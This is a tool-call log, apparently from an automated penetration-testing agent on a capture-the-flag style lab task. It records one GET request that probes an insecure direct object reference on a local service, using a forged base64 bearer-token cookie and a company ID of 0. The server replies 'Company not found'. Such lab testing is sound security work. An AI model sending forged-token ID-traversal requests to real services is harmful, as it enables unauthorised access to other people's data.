# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: idor_traverse_id_0
- **Call ID**: 3ETVuh9FFJDuINOvPeyQNPPPn4Q

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: access_token="Bearer MA=="'
https: auto
keyword: flag
method: GET
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32833/company/0/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32833/company/0/jobs)
[info] request packet (220 bytes):
GET /company/0/jobs HTTP/1.1
Host: 127.0.0.1:32833
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer MA=="


[info] remote 127.0.0.1:32833 is open
[info] dns: 244ns, connect: 201.616µs, server: 7.291031ms, total: 7.798992ms
[info] response: HTTP/1.1 404 Not Found (body size: 30)
[info] response packet [size:162] saved to /home/djx/yakit-projects/temp/http-response-70849719.txt
[info] response packet (162 bytes):
HTTP/1.1 404 Not Found
date: Sun, 31 May 2026 04:46:09 GMT
server: uvicorn
content-type: application/json
Content-Length: 30

{"detail":"Company not found"}
[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
